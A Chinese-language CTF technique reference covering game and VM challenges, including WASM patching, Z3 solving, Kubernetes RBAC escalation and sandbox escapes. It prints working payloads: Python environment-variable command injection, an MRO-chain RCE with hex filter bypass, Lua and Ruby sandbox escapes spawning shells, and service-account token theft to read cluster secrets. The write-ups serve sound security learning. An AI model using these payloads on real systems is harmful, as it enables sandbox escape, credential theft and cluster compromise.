# CTF Misc - 游戏、虚拟机与约束求解 (第 1 部分)

## 目录
- [通过修补利用 WASM 游戏](#wasm-game-exploitation-via-patching)
- [Roblox Place 文件逆向](#roblox-place-file-reversing)
- [PyInstaller 提取](#pyinstaller-extraction)
  - [操作码重映射](#opcode-remapping)
- [Marshal 代码分析](#marshal-code-analysis)
  - [字节码检查技巧](#bytecode-inspection-tips)
- [Python 环境 RCE](#python-environment-rce)
- [Z3 约束求解](#z3-constraint-solving)
  - [YARA 规则配合 Z3](#yara-rules-with-z3)
  - [将类型系统作为约束](#type-systems-as-constraints)
  - [布尔逻辑门网络的 Z3 SAT 求解 (BSidesSF 2026)](#z3-sat-solving-for-boolean-logic-gate-networks-bsidessf-2026)
- [Kubernetes RBAC 绕过](#kubernetes-rbac-bypass)
  - [K8s 权限提升清单](#k8s-privilege-escalation-checklist)
- [浮点精度利用](#floating-point-precision-exploitation)
  - [寻找可利用的值](#finding-exploitable-values)
  - [利用策略](#exploitation-strategy)
  - [为什么有效](#why-it-works)
  - [挑战中的危险信号](#red-flags-in-challenges)
  - [快速测试脚本](#quick-test-script)
- [自定义汇编语言沙箱逃逸 (EHAX 2026)](#custom-assembly-language-sandbox-escape-ehax-2026)
- [通过函数名注入的 Lua 沙箱逃逸 (CSAW CTF 2016)](#lua-sandbox-escape-via-function-name-injection-csaw-ctf-2016)
- [通过 TracePoint.trace 的 Ruby 沙箱逃逸 (HITCON 2017)](#ruby-sandbox-escape-via-tracepointtrace-hitcon-2017)
- [像素采样 BFS 迷宫自动求解器 (HackCon 2018)](#pixel-sampling-bfs-maze-auto-solver-hackcon-2018)
- [参考](#references)

---

## 通过修补利用 WASM 游戏

**模式（Tac Tic Toe, Pragyan 2026）：** 在 WebAssembly 中带有不可战胜 AI 的游戏。证明/验证系统会校验走法，但不检查最优性。

**关键洞察：** 如果证明生成只依赖于走法位置和种子（而不依赖走法是否最优），那么修补 WASM 让 AI 走得很差就能产生一个带有有效证明的可击败游戏。

**修补流程：**
```bash
# 1. Convert WASM binary to text format
wasm2wat main.wasm -o main.wat

# 2. Find the minimax function (look for bestScore initialization)
# Change initial bestScore from -1000 to 1000
# Flip comparison: i64.lt_s -> i64.gt_s (selects worst moves instead of best)

# 3. Recompile
wat2wasm main.wat -o main_patched.wasm
```

**利用：**
```javascript
const go = new Go();
const result = await WebAssembly.instantiate(
  fs.readFileSync("main_patched.wasm"), go.importObject
);
go.run(result.instance);

InitGame(proof_seed);
// Play winning moves against weakened AI
for (const m of [0, 3, 6]) {
    PlayerMove(m);
}
const data = GetWinData();
// Submit data.moves and data.proof to server -> valid!
```

**通用经验：** 在客户端游戏挑战中，始终检查验证/证明系统是否独立于走法质量。如果是，就修补游戏逻辑，而不是尝试击败它。

---

## Roblox Place 文件逆向

**模式（MazeRunna, 0xFun 2026）：** Roblox 游戏，flag 隐藏在较早发布的版本中。最新版本包含一个诱饵 flag。

**第 1 步：从游戏页面 HTML 识别目标 ID：**
```python
placeId = 75864087736017
universeId = 8920357208
```

**第 2 步：通过 Roblox Asset Delivery API 拉取 place 版本：**
```bash
# Requires .ROBLOSECURITY cookie (rotate after CTF!)
for v in 1 2 3; do
  curl -H "Cookie: .ROBLOSECURITY=..." \
    "https://assetdelivery.roblox.com/v2/assetId/${PLACE_ID}/version/$v" \
    -o place_v${v}.rbxlbin
done
```

**第 3 步：解析 .rbxlbin 二进制格式：**
Roblox 二进制 place 格式包含带类型的块：
- **INST** — 定义类桶（Script、Part 等）和引用 ID
- **PROP** — 每个实例的属性值（包括脚本的 `Source`）
- **PRNT** — 形成对象树的父→子关系

```python
# Pseudocode for extracting scripts
for chunk in parse_chunks(data):
    if chunk.type == 'PROP' and chunk.field == 'Source':
        for referent, source in chunk.entries:
            if source.strip():
                print(f"[{get_path(referent)}] {source}")
```

**第 4 步：跨版本 diff 脚本源码。**
- v3（最新）：`Workspace/Stand/Color/Script` → 假 flag
- v2（较旧）：相同路径 → 真实 flag

**关键经验：**
- 始终检查**版本历史**——最新版本可能是诱饵
- Roblox Asset Delivery API 暴露所有已发布的版本
- 使用后立即轮换 `.ROBLOSECURITY` cookie（它是完整的会话令牌）

---

## PyInstaller 提取

```bash
python pyinstxtractor.py packed.exe
# Look in packed.exe_extracted/
```

### 操作码重映射
如果反编译器因操作码错误而失败：
1. 找到被修改的 `opcode.pyc`
2. 构建到原始值的映射
3. 修补目标 .pyc
4. 正常反编译

---

## Marshal 代码分析

```python
import marshal, dis
with open('file.bin', 'rb') as f:
    code = marshal.load(f)
dis.dis(code)
```

### 字节码检查技巧
- `co_consts` 包含字面值（字符串、数字）
- `co_names` 包含引用的名称（函数名、变量）
- `co_code` 是原始字节码
- 使用 `dis.Bytecode(code)` 进行指令级迭代

---

## Python 环境 RCE

```bash
PYTHONWARNINGS=ignore::antigravity.Foo::0
BROWSER="/bin/sh -c 'cat /flag' %s"
```

**其他危险环境变量：**
- `PYTHONSTARTUP` - 交互式启动时执行的脚本
- `PYTHONPATH` - 通过路径劫持注入模块
- `PYTHONINSPECT` - 脚本结束后进入交互式 shell

**PYTHONWARNINGS 的工作原理：** 设置 `PYTHONWARNINGS=ignore::antigravity.Foo::0` 会触发 `import antigravity`，后者通过 `$BROWSER` 打开一个 URL。控制 `$BROWSER` 即可执行任意命令。

---

## Z3 约束求解

```python
from z3 import *

flag = [BitVec(f'f{i}', 8) for i in range(FLAG_LEN)]
s = Solver()
s.add(flag[0] == ord('f'))  # Known prefix
# Add constraints...
if s.check() == sat:
    print(bytes([s.model()[f].as_long() for f in flag]))
```

### YARA 规则配合 Z3
```python
from z3 import *

flag = [BitVec(f'f{i}', 8) for i in range(FLAG_LEN)]
s = Solver()

# Literal bytes
for i, byte in enumerate([0x66, 0x6C, 0x61, 0x67]):
    s.add(flag[i] == byte)

# Character range
for i in range(4):
    s.add(flag[i] >= ord('A'))
    s.add(flag[i] <= ord('Z'))

if s.check() == sat:
    m = s.model()
    print(bytes([m[f].as_long() for f in flag]))
```

### 将类型系统作为约束
**OCaml GADT / 高级类型编码约束。**

不要编译——用正则提取约束并用 Z3 求解：
```python
import re
from z3 import *

matches = re.findall(r"\(\s*([^)]+)\s*\)\s*(\w+)_t", source)
# Convert to Z3 constraints and solve
```

### 布尔逻辑门网络的 Z3 SAT 求解 (BSidesSF 2026)

**模式（flag-factory-pro）：** 一个“产品密钥”验证系统实现为由导线连接的 250 个布尔逻辑门（AND、OR、XOR、NOT）网络。给定 125 个布尔输入位以及门真值（所有门都必须输出 True），求输入位的一组有效赋值。这是一个经典的可用 Z3 求解的可满足性（SAT）问题。

```python
from z3 import *
import base64

# Parse the gate network from challenge data
data = base64.b64decode(registration_request)
gates = parse_gates(data)  # List of (gate_type, input_wires, output_wire)

# Create 125 boolean variables for input bits
inputs = [Bool(f"x_{i}") for i in range(125)]

# Map wire IDs to Z3 expressions
wires = {i: inputs[i] for i in range(125)}

solver = Solver()
for gate_type, in1, in2, out in gates:
    w1 = wires[in1]
    w2 = wires[in2] if in2 is not None else None

    if gate_type == "AND":
        wires[out] = And(w1, w2)
    elif gate_type == "OR":
        wires[out] = Or(w1, w2)
    elif gate_type == "XOR":
        wires[out] = Xor(w1, w2)
    elif gate_type == "NOT":
        wires[out] = Not(w1)

    # All gate outputs must be True
    solver.add(wires[out] == True)

if solver.check() == sat:
    model = solver.model()
    # Extract 125 bits, encode as base32 in 5-bit groups
    # model_completion=True so unconstrained inputs evaluate to False instead of None
    bits = [1 if is_true(model.eval(inputs[i], model_completion=True)) else 0 for i in range(125)]
    # Convert to product key format
    key = bits_to_base32(bits)
    print(f"Product key: {key}")
```

**关键洞察：** 布尔逻辑门网络可以直接表达为 Z3 约束。每个门变成一个约束（`And`、`Or`、`Xor`、`Not`），而所有输出为 True 的要求约束了解空间。即使有 125 个输入变量和 250 个门，Z3 也能在毫秒级求解。任何具有可观测验证逻辑的“keygen”或“产品密钥”挑战都可以这样建模。

**何时识别：** 挑战涉及产品密钥验证、许可证密钥生成、电路/门图或注册码校验。如果验证逻辑可提取（从二进制、网络抓包或提供的规范中），将其建模为 SAT/SMT 问题。Z3 能处理布尔、位向量、整数和实数算术约束。

**参考：** BSidesSF 2026 "flag-factory-pro"

---

## Kubernetes RBAC 绕过

**模式（CTFaaS, LACTF 2026）：** 声称提供 ServiceAccount 隔离的容器部署器。

**攻击链：**
1. 部署探测容器，读取 Pod 内 ServiceAccount 令牌 `/var/run/secrets/kubernetes.io/serviceaccount/token`
2. 验证该令牌可冒充部署器 SA（常见配置错误）
3. 创建带 `hostPath` 卷挂载 `/` 的 Pod -> 读取节点文件系统
4. 提取 kubeconfig（例如 `/etc/rancher/k3s/k3s.yaml`）
5. 使用节点凭据访问隐藏命名空间并读取 secrets

```bash
# From inside pod:
TOKEN=$(cat /var/run/secrets/kubernetes.io/serviceaccount/token)
curl -k -H "Authorization: Bearer $TOKEN" \
  https://kubernetes.default.svc/api/v1/namespaces/hidden/secrets/flag
```

### K8s 权限提升清单
- 检查 RBAC：`kubectl auth can-i --list`
- 查找 Pod 创建权限（能否创建特权 Pod）
- 检查 PSP/PSA 中是否允许 hostPath 卷挂载
- 在其他 Pod 的环境变量中寻找 secrets
- 检查 service mesh sidecar 是否泄露凭据

---

## 浮点精度利用

**模式（Spare Me Some Change）：** 大乘数放大微小浮点误差的交易/经济类游戏。

**关键洞察：** 当十进制值（0.01-0.99）乘以大数（例如 1e15）时，浮点表示误差会产生可利用的小数余数。

### 寻找可利用的值
```python
mult = 1000000000000000  # 10^15

# Find values where multiplication creates useful fractional errors
for i in range(1, 100):
    x = i / 100.0
    result = x * mult
    frac = result - int(result)
    if frac > 0:
        print(f'x={x}: {result} (fraction={frac})')

# Common values with positive fractions:
# 0.07 -> 70000000000000.0078125
# 0.14 -> 140000000000000.015625
# 0.27 -> 270000000000000.03125
# 0.56 -> 560000000000000.0625
```

### 利用策略
1. **识别约束**：需要 `balance >= price` 且 `inventory >= fee`
2. **寻找有利的 FP 误差**：找到 `x * mult` 具有正小数部分的值
3. **关键技巧**：卖出 inventory 的整数部分，保留小数部分的“免费资金”

**示例（时间旅行交易游戏）：**
```text
Initial: balance=5.00, inventory=0.00, flag_price=5.00, fee=0.05
Multiplier: 1e15 (time travel)

# Buy 0.56, travel through time:
balance = (5.0 - 0.56) * 1e15 = 4439999999999999.5
inventory = 0.56 * 1e15 = 560000000000000.0625

# Sell exactly 560000000000000 (integer part):
balance = 4439999999999999.5 + 560000000000000 = 5000000000000000.0 (FP rounds!)
inventory = 560000000000000.0625 - 560000000000000 = 0.0625 > 0.05 fee

# Now: balance >= flag_price AND inventory >= fee
```

### 为什么有效
- Float64 约有 15-16 位有效数字精度
- `(5.0 - 0.56) * 1e15` 丢失精度 -> 相加时舍入为精确的 5e15
- `0.56 * 1e15` 将 0.0625 的小数保留为“免费 inventory”
- 不对称舍入使你获得的总价值略高于最初

### 挑战中的危险信号
- "时间旅行会放大一切"（大乘数）
- 带买入/卖出 + 特殊动作的交易游戏
- 带手续费或阈值的十进制货币
- 某些操作后"不允许小数"（强制整数交易）
- 起始值用普通数学似乎不可能获胜

### 快速测试脚本
```python
def find_exploit(mult, balance_needed, inventory_needed):
    """Find x where selling int(x*mult) gives balance>=needed with inv>=needed"""
    for i in range(1, 500):
        x = i / 100.0
        if x >= 5.0:  # Can't buy more than balance
            break
        inv_after = x * mult
        bal_after = (5.0 - x) * mult

        # Sell integer part of inventory
        sell = int(inv_after)
        final_bal = bal_after + sell
        final_inv = inv_after - sell

        if final_bal >= balance_needed and final_inv >= inventory_needed:
            print(f'EXPLOIT: buy {x}, sell {sell}')
            print(f'  final_balance={final_bal}, final_inventory={final_inv}')
            return x
    return None

# Example usage:
find_exploit(1e15, 5e15, 0.05)  # Returns 0.56
```

---

## 自定义汇编语言沙箱逃逸 (EHAX 2026)

**模式（Chusembly）：** 在 Python 后端上运行自定义指令集（LD、PUSH、PROP、CALL、IDX 等）的 Web 应用。安全检查只阻止源代码中的“flag”一词。

**关键洞察：** `PROP`（属性访问）和 `CALL`（函数调用）指令允许从任意对象遍历 Python 的 MRO 链以实现 RCE，类似 Jinja2 SSTI。

**利用链：**
```text
LD 0x48656c6c6f A     # Load "Hello" string into register A
PROP __class__ A      # str → <class 'str'>
PROP __base__ E       # str → <class 'object'> (E = result register)
PROP __subclasses__ E # object → bound method
CALL E                # object.__subclasses__() → list of all classes
# Find os._wrap_close at index 138 (varies by Python version)
IDX 138 E             # subclasses[138] = os._wrap_close
PROP __init__ E       # get __init__ method
PROP __globals__ E    # access function globals
# Use __getitem__ to access builtins without triggering keyword filter
PUSH 0x5f5f6275696c74696e735f5f  # "__builtins__" as hex
CALL __getitem__ E               # globals["__builtins__"]
# Bypass "flag" keyword filter with hex encoding
PUSH 0x666c61672e747874          # "flag.txt" as hex
CALL open E                      # open("flag.txt")
CALL read E                      # read file contents
STDOUT E                         # print flag
```

**过滤器绕过技巧：**
- **十六进制编码字符串：** `0x666c61672e747874` → `"flag.txt"` 绕过关键字过滤器
- **用 os.popen 执行 shell：** 如果文件路径未知，使用 `os.popen('ls /').read()` 然后 `os.popen('cat /flag*').read()`
- **子类索引发现：** 遍历 `__subclasses__()` 列表以找到有用的类（os._wrap_close、subprocess.Popen 等）

**自定义语言挑战的通用方法：**
1. **阅读文档：** 检查 `/docs`、`/help`、`/api` 端点以获取指令参考
2. **寻找结果寄存器：** 许多自定义语言有专门用于返回值的寄存器
3. **测试字符串处理：** 尝试十六进制编码字符串以绕过关键字过滤器
4. **串联 Python MRO：** 任何 Python 字符串对象 → `__class__.__base__.__subclasses__()` → RCE
5. **错误消息泄露信息：** 有意触发的错误会暴露 Python 内部和可用的类

---

## 通过函数名注入的 Lua 沙箱逃逸 (CSAW CTF 2016)

通过名称过滤 `load()` 和 `os.execute()` 的 Lua 沙箱，如果函数引用存在于其他可访问的表中，或通过函数名的字符串拼接，就可以被绕过。

```lua
-- Common Lua sandbox restrictions:
-- os.execute blocked, load blocked, require blocked

-- Bypass 1: If string.find is available, use it to test for allowed functions
-- then access via table indexing
local f = os["execute"]  -- table index bypass if only os.execute() call is blocked
f("cat /flag")

-- Bypass 2: Use loadstring (alias for load in Lua 5.1)
loadstring("os.execute('cat /flag')")()

-- Bypass 3: Via debug library (if available)
debug.getregistry()  -- access internal Lua registry

-- Bypass 4: Bytecode execution (compile outside, load bytecode)
-- Compile payload: luac -o payload.luac payload.lua
-- Load bytecode in sandbox (may bypass source-level filters)

-- Bypass 5: Concatenation to build function names
local cmd = "exe" .. "cute"
os[cmd]("cat /flag")

-- Bypass 6: Via io library
io.popen("cat /flag"):read("*a")
```

**关键洞察：** Lua 沙箱通常过滤特定的函数*调用*，但不过滤*表查找*。通过表索引（`os["execute"]`）、函数名字符串拼接或替代 I/O 库（`io.popen`）访问被阻止的函数。还要检查 `loadstring`（Lua 5.1 中 `load` 的别名）是否未被阻止。

---

## 通过 TracePoint.trace 的 Ruby 沙箱逃逸 (HITCON 2017)

**模式：** Ruby 沙箱使用 `set_trace_func` 监控执行并阻止危险调用。绕过方法：为 `TracePoint` 的 `:c_call` 事件注册钩子。TracePoint 在 C 扩展层触发，早于 Ruby 层的 `set_trace_func` 钩子激活。

```ruby
TracePoint.trace(:c_call) do |tp|
  system('sh')
end
```

钩子会在下一次 C 层调用（例如 `puts`、任意方法调用）时触发，在沙箱监控器能拦截之前执行 `system('sh')`。

**为何有效：** `TracePoint`（Ruby 2.0 引入）的运行层级低于 `set_trace_func`。当调用任何 C 实现的方法时，`:c_call` 钩子会触发，这发生在 `set_trace_func` 所依赖的 Ruby 事件系统处理该事件之前。

**关键洞察：** 在 Ruby 中 `TracePoint` 的运行层级低于 `set_trace_func`——C 调用钩子早于 Ruby 层事件钩子触发，从而实现沙箱逃逸。任何后续的 C 方法调用（即使是良性调用）都会触发 payload。

---

## 像素采样 BFS 迷宫自动求解器 (HackCon 2018)

**模式：** 挑战以流式传输网格迷宫的 PNG，并要求玩家在很紧的时间限制内输入 WASD 移动。大规模手动求解不可能，但迷宫是均匀网格——每个单元格恰好 `N` 像素宽，每堵墙宽 1 个单元格。

**求解器流水线：**
```python
import requests, numpy as np
from collections import deque
from PIL import Image
from io import BytesIO

CELL = 10  # measured cell width in pixels

def fetch_grid(url):
    img = np.array(Image.open(BytesIO(requests.get(url).content)).convert('L'))
    rows, cols = img.shape[0] // CELL, img.shape[1] // CELL
    # 1 = wall (dark pixel at cell center), 0 = open
    grid = [[1 if img[r*CELL + CELL//2, c*CELL + CELL//2] < 128 else 0
             for c in range(cols)] for r in range(rows)]
    return grid

def bfs(grid, start, goal):
    dirs = [(-1, 0, 'W'), (1, 0, 'S'), (0, -1, 'A'), (0, 1, 'D')]
    q = deque([(start, '')])
    seen = {start}
    while q:
        (r, c), path = q.popleft()
        if (r, c) == goal:
            return path
        for dr, dc, m in dirs:
            nr, nc = r + dr, c + dc
            if (0 <= nr < len(grid) and 0 <= nc < len(grid[0])
                    and grid[nr][nc] == 0 and (nr, nc) not in seen):
                seen.add((nr, nc))
                q.append(((nr, nc), path + m))
```

检查图像第一行一次即可测得 `CELL`；之后同一挑战系列中的每个迷宫都能解码为布尔网格，BFS 在毫秒内给出移动序列。

**关键洞察：** 任何图像驱动的 CTF 游戏都可以通过每个逻辑单元采样一个像素转化为图问题——选择单元格中心，而不是边界，这样墙壁厚度不会污染结果。构建网格、BFS，并输出移动字符串。同样的模式也适用于颜色编码迷宫（`img[r*CELL+CELL//2, c*CELL+CELL//2]` 配合 RGB 比较）以及经过仿射校正后的 3D 等距网格。

**参考：** HackCon 2018 — writeup 10764

---

## 参考
- Pragyan 2026 "Tac Tic Toe"：WASM minimax 修补
- LACTF 2026 "CTFaaS"：通过 hostPath 的 K8s RBAC 绕过
- 0xL4ugh CTF：PyInstaller + 操作码重映射
- 0xFun 2026 "MazeRunna"：Roblox 版本历史 + 二进制 place 文件解析
- EHAX 2026 "Chusembly"：带 Python MRO 链 RCE 的自定义汇编语言
- HITCON 2017：Ruby TracePoint 沙箱逃逸

---

另见：[games-and-vms-2.md](games-and-vms-2.md)，了解 cookie 检查点暴力破解、Flask cookie 游戏状态泄露、WebSocket 游戏操纵、仅服务器时间验证绕过、De Bruijn 序列、Brainfuck 插桩以及 WASM 内存操纵。

另见：[games-and-vms-3.md](games-and-vms-3.md)，了解 memfd_create 打包二进制、带 HMAC 承诺-揭示和 GF(256) Nim 的多阶段加密游戏、模拟器 ROM 切换状态保留、Python marshal 代码注入、Benford 定律绕过、并行连接预言机中继、nonogram 求解器流水线、100 囚犯问题、通过 emoji 标识符逃逸 C 代码 jail，以及 BuildKit 守护进程构建密钥利用。
